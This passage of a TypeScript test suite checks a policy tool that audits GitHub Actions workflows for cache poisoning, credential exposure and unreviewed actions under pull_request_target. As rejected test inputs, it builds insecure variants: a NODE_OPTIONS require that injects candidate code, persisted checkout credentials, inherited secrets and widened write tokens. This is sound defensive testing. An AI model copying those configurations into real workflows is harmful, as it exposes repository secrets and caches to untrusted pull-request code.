      ],
      [
        'ruby/setup-ruby bundler-cache',
        { uses: `Ruby/Setup-Ruby@${SHA}`, with: { 'bundler-cache': true } },
        [WRITE],
      ],
      [
        'ruby/setup-ruby without bundler-cache',
        { uses: `ruby/setup-ruby@${SHA}` },
        [],
      ],
      [
        'pnpm/setup cache',
        { uses: PNPM_SETUP_ACTION, with: { install: false, cache: true } },
        [WRITE],
      ],
      [
        'pnpm/setup at an unreviewed pin',
        { uses: `pnpm/setup@${SHA}`, with: { install: false } },
        [UNREVIEWED],
      ],
      [
        'pnpm/setup at the reviewed pin, any case',
        { uses: PNPM_SETUP_ACTION.toUpperCase(), with: { install: false } },
        [],
      ],
      [
        'an unreviewed cache-capable action',
        { uses: `astral-sh/setup-uv@${SHA}` },
        [UNREVIEWED],
      ],
      [
        'reviewed signed pnpm JS bootstrap',
        { name: 'Setup pinned pnpm', uses: VERIFIED_PNPM_SETUP_ACTION },
        [],
      ],
      [
        'reviewed signed pnpm bootstrap with the exact non-Intel condition',
        {
          name: 'Setup pinned pnpm',
          uses: VERIFIED_PNPM_SETUP_ACTION,
          if: PNPM_SETUP_NATIVE_GUARD,
        },
        [],
      ],
      [
        'signed pnpm bootstrap with an unreviewed condition',
        {
          name: 'Setup pinned pnpm',
          uses: VERIFIED_PNPM_SETUP_ACTION,
          if: 'always()',
        },
        [UNREVIEWED],
      ],
      [
        'signed pnpm bootstrap at a different source',
        {
          name: 'Setup pinned pnpm',
          uses: VERIFIED_PNPM_SETUP_ACTION.replace(/@.*/, `@${SHA}`),
        },
        [UNREVIEWED],
      ],
      [
        'signed pnpm bootstrap with candidate environment',
        {
          name: 'Setup pinned pnpm',
          uses: VERIFIED_PNPM_SETUP_ACTION,
          env: { NODE_OPTIONS: '--require=./candidate.js' },
        },
        [UNREVIEWED],
      ],
      ['a local action', { uses: './.github/actions/anything' }, [UNREVIEWED]],
      ['a docker action', { uses: 'docker://alpine:3' }, [UNREVIEWED]],
      [
        'CodeQL dependency caching',
        {
          uses: `github/codeql-action/init@${SHA}`,
          with: { 'trap-caching': false, 'dependency-caching': 'full' },
        },
        [WRITE],
      ],
      [
        'CodeQL restore-only dependency caching',
        {
          uses: `github/codeql-action/init@${SHA}`,
          with: { 'trap-caching': false, 'dependency-caching': 'restore' },
        },
        [],
      ],
    ])('%s', (_name, step, messages) => {
      const [file, document] = [
        '.github/workflows/synthetic.yml',
        oneStepWorkflow({ pull_request_target: {} }, step as Step).document,
      ];
      expect(cacheFindings([{ file, document }])).toEqual(
        messages.map((message) => ({ file, jobId: 'build', message })),
      );
    });

    const setTrap = (value: unknown) => (init: Step) => {
      (init.with as Record<string, unknown>)['trap-caching'] = value;
    };
    test.each([
      [
        'trap-caching removed',
        (init: Step) => delete init.with?.['trap-caching'],
      ],
      ['trap-caching: true', setTrap(true)],
      ['an always-true expression', setTrap(expr('true'))],
      [
        'a different event expression',
        setTrap(expr("github.event_name == 'push'")),
      ],
    ])('the real CodeQL init is refused with %s', (_name, mutate) => {
      const workflows = real();
      const init = docOf(workflows, SECURITY).jobs.codeql.steps?.find((step) =>
        String(step.uses).startsWith('github/codeql-action/init@'),
      ) as Step;
      expect(init.with?.['trap-caching']).toBe(
        expr("github.event_name != 'pull_request_target'"),
      );
      mutate(init);
      expect(cacheFindings(workflows)).toEqual([
        { file: SECURITY, jobId: 'codeql', message: TRAP },
      ]);
    });

    test('CodeQL init may turn trap-caching off outright', () => {
      const workflows = real();
      const init = docOf(workflows, SECURITY).jobs.codeql.steps?.find((step) =>
        String(step.uses).startsWith('github/codeql-action/init@'),
      ) as Step;
      setTrap(false)(init);
      expect(cacheFindings(workflows)).toEqual([]);
    });
  });

  describe('every untrusted trigger is covered', () => {
    test.each(
      UNTRUSTED.flatMap((trigger) => [
        [trigger, 'string', trigger],
        [trigger, 'array', ['push', trigger]],
        [trigger, 'map', { push: {}, [trigger]: {} }],
      ]),
    )('a cache save under %s (%s form) is refused', (_trigger, _form, on) => {
      const workflow = oneStepWorkflow(on, SAVE);
      expect(cacheFindings([workflow])).toEqual([
        { file: workflow.file, jobId: 'build', message: WRITE },
      ]);
    });

    test.each(['push', 'schedule', 'workflow_dispatch'])(
      "the same save under %s alone is not this rule's concern (control)",
      (trigger) => {
        expect(
          cacheFindings([oneStepWorkflow({ [trigger]: {} }, SAVE)]),
        ).toEqual([]);
      },
    );
  });
});

describe('Intel macOS pnpm provisioning (#2675)', () => {
  type Step = Record<string, unknown>;
  type Job = {
    'runs-on'?: unknown;
    strategy?: { matrix?: { include?: Array<Record<string, unknown>> } };
    steps: Step[];
  };
  const PORTABLE = '.github/workflows/portable-server-archives.yml';
  const RELEASE = '.github/workflows/release.yml';
  const INTEL_JOBS = [
    [PORTABLE, 'archive'],
    [RELEASE, 'desktop-macos'],
  ] as const;
  // Pinned literals, independent of the constants under test.
  const NATIVE_GUARD = "runner.os != 'macOS' || runner.arch != 'X64'";
  const JS_GUARD = "runner.os == 'macOS' && runner.arch == 'X64'";
  const INTEL_MESSAGE = expect.stringContaining(
    'a job that can run on Intel macOS must guard pnpm/setup',
  );

  function corpusWith(
    file: string,
    jobId: string,
    mutate?: (job: Job) => void,
  ) {
    const workflows = readWorkflowDocuments().map((workflow) => ({
      ...workflow,
      document: structuredClone(workflow.document),
    }));
    const target = workflows.find((workflow) => workflow.file === file);
    if (!target) throw new Error(`Expected ${file}.`);
    const job = (target.document as { jobs: Record<string, Job> }).jobs[jobId];
    if (!job) throw new Error(`Expected ${file} job ${jobId}.`);
    mutate?.(job);
    return { workflows, job };
  }
  const nativeSetup = (job: Job) => {
    const step = job.steps.find(
      (candidate) =>
        String(candidate.uses).startsWith('pnpm/setup@') ||
        candidate.uses === VERIFIED_PNPM_SETUP_ACTION,
    );
    if (!step) throw new Error('Expected a pinned pnpm setup.');
    return step;
  };
  const withoutJsStep = (job: Job) => {
    job.steps = job.steps.filter(
      (step) => step.name !== PNPM_JS_SETUP_STEP.name,
    );
  };
  const findingsFor = (
    workflows: ReturnType<typeof corpusWith>['workflows'],
    file: string,
    jobId: string,
  ) =>
    persistentRunnerPolicyFindings(workflows).filter(
      (finding) => finding.file === file && finding.jobId === jobId,
    );

  test.each(INTEL_JOBS)(
    'the checked-in %s %s job is clean and provisions JS pnpm only on Intel',
    (file, jobId) => {
      const { workflows, job } = corpusWith(file, jobId);
      expect(findingsFor(workflows, file, jobId)).toEqual([]);
      // Non-vacuity: this job really has an Intel leg and an Apple one.
      const runners = (job.strategy?.matrix?.include ?? []).map(
        (entry) => entry.runner,
      );
      expect(runners).toContain('macos-15-intel');
      expect(runners).toContain('macos-15');
      expect(nativeSetup(job).if).toBe(NATIVE_GUARD);
      const js = job.steps.find(
        (step) => step.name === PNPM_JS_SETUP_STEP.name,
      );
      expect(js).toEqual({ ...PNPM_JS_SETUP_STEP });
      expect(js?.if).toBe(JS_GUARD);
      expect(PNPM_SETUP_NATIVE_GUARD).toBe(NATIVE_GUARD);
      // pnpm must be on PATH before setup-node (release caches with pnpm).
      const setupNode = job.steps.findIndex((step) =>
        String(step.uses).startsWith('actions/setup-node@'),
      );
      expect(job.steps.indexOf(js as Step)).toBeLessThan(setupNode);
    },
  );

  test.each(INTEL_JOBS)(
    'refuses %s %s reverted to unguarded pnpm/setup',
    (file, jobId) => {
      const { workflows } = corpusWith(file, jobId, (job) => {
        delete nativeSetup(job).if;
        withoutJsStep(job);
      });
      expect(
        findingsFor(workflows, file, jobId).map(({ message }) => message),
      ).toContainEqual(INTEL_MESSAGE);
    },
  );

  test.each(INTEL_JOBS)(
    'refuses %s %s with the guard but no JS pnpm step',
    (file, jobId) => {
      const { workflows } = corpusWith(file, jobId, withoutJsStep);
      expect(
        findingsFor(workflows, file, jobId).map(({ message }) => message),
      ).toContainEqual(INTEL_MESSAGE);
    },
  );

  test.each(INTEL_JOBS)(
    'refuses a drifted JS pnpm step in %s %s',
    (file, jobId) => {
      const { workflows } = corpusWith(file, jobId, (job) => {
        const js = job.steps.find(
          (step) => step.name === PNPM_JS_SETUP_STEP.name,
        );
        if (!js) throw new Error('Expected the JS pnpm step.');
        js.run = String(js.run).replace(
          'npm pack "$manager"',
          'npm pack pnpm@latest',
        );
      });
      const messages = findingsFor(workflows, file, jobId).map(
        ({ message }) => message,
      );
      expect(messages).toContain(
        `'${PNPM_JS_SETUP_STEP.name}' must match PNPM_JS_SETUP_STEP exactly`,
      );
      expect(messages).toContainEqual(INTEL_MESSAGE);
    },
  );

  test('refuses any other condition on pnpm/setup', () => {
    const { workflows } = corpusWith(PORTABLE, 'archive', (job) => {
      nativeSetup(job).if = 'always()';
    });
    const messages = findingsFor(workflows, PORTABLE, 'archive').map(
      ({ message }) => message,
    );
    expect(messages).toContainEqual(INTEL_MESSAGE);
    // The base-controlled PR policy stops admitting the bootstrap, too.
    expect(messages).toContain(
      'base-controlled PR workflows must not add unreviewed custom actions or reusable execution',
    );
  });

  function oneJob(runsOn: unknown, steps: Step[]) {
    return [
      {
        file: '.github/workflows/synthetic.yml',
        document: {
          on: { push: {} },
          jobs: { build: { 'runs-on': runsOn, steps } },
        },
      },
    ];
  }
  const unguarded = {
    name: 'Setup pinned pnpm',
    uses: PNPM_SETUP_ACTION,
    with: { install: false },
  };

  test.each(['macos-15-intel', 'macos-13', 'macos-15-large'])(
    'refuses unguarded pnpm/setup on %s',
    (label) => {
      expect(
        persistentRunnerPolicyFindings(oneJob(label, [unguarded])).map(
          ({ message }) => message,
        ),
      ).toContainEqual(INTEL_MESSAGE);
    },
  );

  test.each(['macos-15', 'macos-15-xlarge', 'ubuntu-latest', 'windows-latest'])(
    'leaves unguarded pnpm/setup alone on %s (false-positive control)',
    (label) => {
      expect(
        persistentRunnerPolicyFindings(oneJob(label, [unguarded])).map(
          ({ message }) => message,
        ),
      ).not.toContainEqual(INTEL_MESSAGE);
    },
  );

  test('does not require the native pnpm Intel workaround for verified JS setup in another job', () => {
    expect(
      persistentRunnerPolicyFindings(
        oneJob('macos-15-intel', [
          { name: 'Setup pinned pnpm', uses: VERIFIED_PNPM_SETUP_ACTION },
        ]),
      ).map(({ message }) => message),
    ).not.toContainEqual(INTEL_MESSAGE);
  });
});

describe('landing policy revision and credential binding', () => {
  function fixture() {
    const entry = readWorkflowDocuments().find(
      ({ file }) => file === '.github/workflows/landing-automation.yml',
    );
    if (!entry) throw new Error('Expected the checked-in landing workflow');
    return {
      file: entry.file,
      document: structuredClone(entry.document) as {
        jobs: Record<
          string,
          {
            steps: ParsedWorkflowStep[];
            permissions?: Record<string, string>;
            concurrency?: Record<string, string | boolean>;
          }
        >;
      },
    };
  }

  test('admits the reviewed workflow-revision checkout topology', () => {
    expect(persistentRunnerPolicyFindings([fixture()])).toEqual([]);
  });

  test('rejects granting the dequeue workflow write access to commit statuses', () => {
    const entry = fixture();
    const permissions = entry.document.jobs.dequeue.permissions;
    if (!permissions) throw new Error('Expected dequeue job permissions');
    permissions.statuses = 'write';
    expect(persistentRunnerPolicyFindings([entry])).toContainEqual({
      file: entry.file,
      jobId: 'arm',
      message:
        'landing automation must retain its exact reviewed trusted-base credential topology',
    });
  });

  test('refuses a dequeue concurrency change before adapting the workflow for older actionlint', () => {
    const entry = fixture();
    expect(legacyActionlintSources([entry])[0].source).not.toContain(
      'queue: max',
    );
    const concurrency = entry.document.jobs.dequeue.concurrency;
    if (!concurrency) throw new Error('Expected serialized dequeue workflow');
    concurrency.group = 'separate-retry-group';
    expect(() => legacyActionlintSources([entry])).toThrow(
      /Unreviewed FIFO job dequeue/,
    );
  });

  test.each([
    ['arm', `\${{ github.event.pull_request.base.sha || github.sha }}`],
    ['dequeue', `\${{ github.event.pull_request.base.sha }}`],
    ['arm', `\${{ github.event.pull_request.head.sha }}`],
    ['dequeue', `\${{ github.event.pull_request.head.sha }}`],
    ['arm', 'main'],
    ['dequeue', 'main'],
  ])('rejects %s helper checkout at %s', (job, ref) => {
    const entry = fixture();
    const checkout = entry.document.jobs[job].steps.find((step) =>
      String(step.uses).startsWith('actions/checkout@'),
    );
    if (!checkout?.with) throw new Error('Expected reviewed checkout');
    checkout.with.ref = ref;
    expect(persistentRunnerPolicyFindings([entry])).toContainEqual({
      file: entry.file,
      jobId: 'arm',
      message:
        'landing automation must retain its exact reviewed trusted-base credential topology',
    });
  });

  test('rejects persisted credentials in the trusted checkout', () => {
    const entry = fixture();
    const checkout = entry.document.jobs.dequeue.steps.find((step) =>
      String(step.uses).startsWith('actions/checkout@'),
    );
    if (!checkout?.with) throw new Error('Expected reviewed checkout');
    checkout.with['persist-credentials'] = true;
    expect(persistentRunnerPolicyFindings([entry])).toContainEqual({
      file: entry.file,
      jobId: 'arm',
      message:
        'landing automation must retain its exact reviewed trusted-base credential topology',
    });
  });
});

describe('the org docs gate runs on pull requests through one exact reviewed call', () => {
  const FILE = '.github/workflows/docs-kit.yml';
  // Literals pinned independently of the gate's constants, so the gate and
  // this suite cannot drift together.
  const REVIEWED_CALLEE =
    'kontourai/.github/.github/workflows/docs-gate.yml@ac67c2a7484cc79cc51f81fa8b68c855c3879f94';
  const HEAD_REPOSITORY =
    // biome-ignore lint/suspicious/noTemplateCurlyInString: literal GitHub expression.
    "${{ github.event_name == 'pull_request_target' && github.event.pull_request.head.repo.full_name || github.repository }}";
  const HEAD_REF =
    // biome-ignore lint/suspicious/noTemplateCurlyInString: literal GitHub expression.
    "${{ github.event_name == 'pull_request_target' && github.event.pull_request.head.sha || github.sha }}";
  const CHECKOUT =
    'base-controlled PR jobs must explicitly check out the pull-request head repository and SHA';
  const HOSTED =
    'base-controlled PR workflows must run candidate code only on GitHub-hosted runners';
  const UNREVIEWED =
    'pull-request and merge-queue workflows may only use actions and reusable workflows whose cache behavior is reviewed in UNTRUSTED_ACTION_CACHE_POLICY';
  const PERMISSION =
    'base-controlled PR job permission overrides must declare only permissions: { contents: read }';

  type GateJob = Record<string, unknown> & {
    permissions: Record<string, unknown>;
    with: Record<string, unknown>;
  };
  function realDocsKitWorkflow() {
    const workflow = readWorkflowDocuments().find(({ file }) => file === FILE);
    if (!workflow)
      throw new Error('Expected the checked-in docs-kit workflow.');
    return structuredClone(workflow.document) as {
      on: Record<string, unknown>;
      jobs: { gate: GateJob };
    };
  }
  const findingsFor = (file: string, document: unknown) =>
    persistentRunnerPolicyFindings([{ file, document }]).filter(
      (finding: { file: string }) => finding.file === file,
    );

  test('the checked-in workflow is the reviewed call on pull requests and the merge queue', () => {
    const document = realDocsKitWorkflow();
    expect(DOCS_GATE_REUSABLE_WORKFLOW).toBe(REVIEWED_CALLEE);
    expect(Object.keys(document.on)).toEqual(
      expect.arrayContaining(['pull_request_target', 'merge_group']),
    );
    expect(document.on).not.toHaveProperty('pull_request');
    // The queue's merge_group run already checked the SHA a push would.
    expect(document.on).not.toHaveProperty('push');
    expect(document.jobs.gate.uses).toBe(REVIEWED_CALLEE);
    expect(document.jobs.gate.with.repository).toBe(HEAD_REPOSITORY);
    expect(document.jobs.gate.with.ref).toBe(HEAD_REF);
    expect(document.jobs.gate.permissions).toEqual({ contents: 'read' });
    expect(document.jobs.gate).not.toHaveProperty('secrets');
    expect(findingsFor(FILE, document)).toEqual([]);
  });

  test.each([
    [
      'checks out the base branch instead of the head SHA',
      (job: GateJob) => {
        // biome-ignore lint/suspicious/noTemplateCurlyInString: literal GitHub expression.
        job.with.ref = '${{ github.sha }}';
      },
      [CHECKOUT, HOSTED],
    ],
    [
      'checks out the base repository for a fork',
      (job: GateJob) => {
        // biome-ignore lint/suspicious/noTemplateCurlyInString: literal GitHub expression.
        job.with.repository = '${{ github.repository }}';
      },
      [CHECKOUT, HOSTED],
    ],
    [
      'omits the head inputs, so the callee checks out the base',
      (job: GateJob) => {
        delete job.with.repository;
        delete job.with.ref;
      },
      [CHECKOUT, HOSTED],
    ],
    [
      'calls the superseded revision that ran npx inside the checkout',
      (job: GateJob) => {
        job.uses =
          'kontourai/.github/.github/workflows/docs-gate.yml@091ffabdaf151f0d873d40ac03a85855deee2a55';
      },
      [CHECKOUT, HOSTED, UNREVIEWED],
    ],
    [
      'passes secrets to the callee',
      (job: GateJob) => {
        job.secrets = 'inherit';
      },
      [CHECKOUT, HOSTED],
    ],
    [
      'widens the job token',
      (job: GateJob) => {
        job.permissions.contents = 'write';
      },
      [CHECKOUT, HOSTED, PERMISSION],
    ],
  ])('refuses a call that %s', (_name, mutate, expected) => {
    const document = realDocsKitWorkflow();
    mutate(document.jobs.gate);
    const messages = findingsFor(FILE, document).map(
      (finding: { message: string }) => finding.message,
    );
    expect(messages).toEqual(expect.arrayContaining(expected));
  });

  test('admits the exact call only in docs-kit.yml', () => {
    const file = '.github/workflows/docs-kit-copy.yml';
    expect(
      findingsFor(file, realDocsKitWorkflow()).map(
        (finding: { message: string }) => finding.message,
      ),
    ).toContain(
      'pull_request_target is reserved for reviewed base-controlled PR workflows',
    );
  });
});
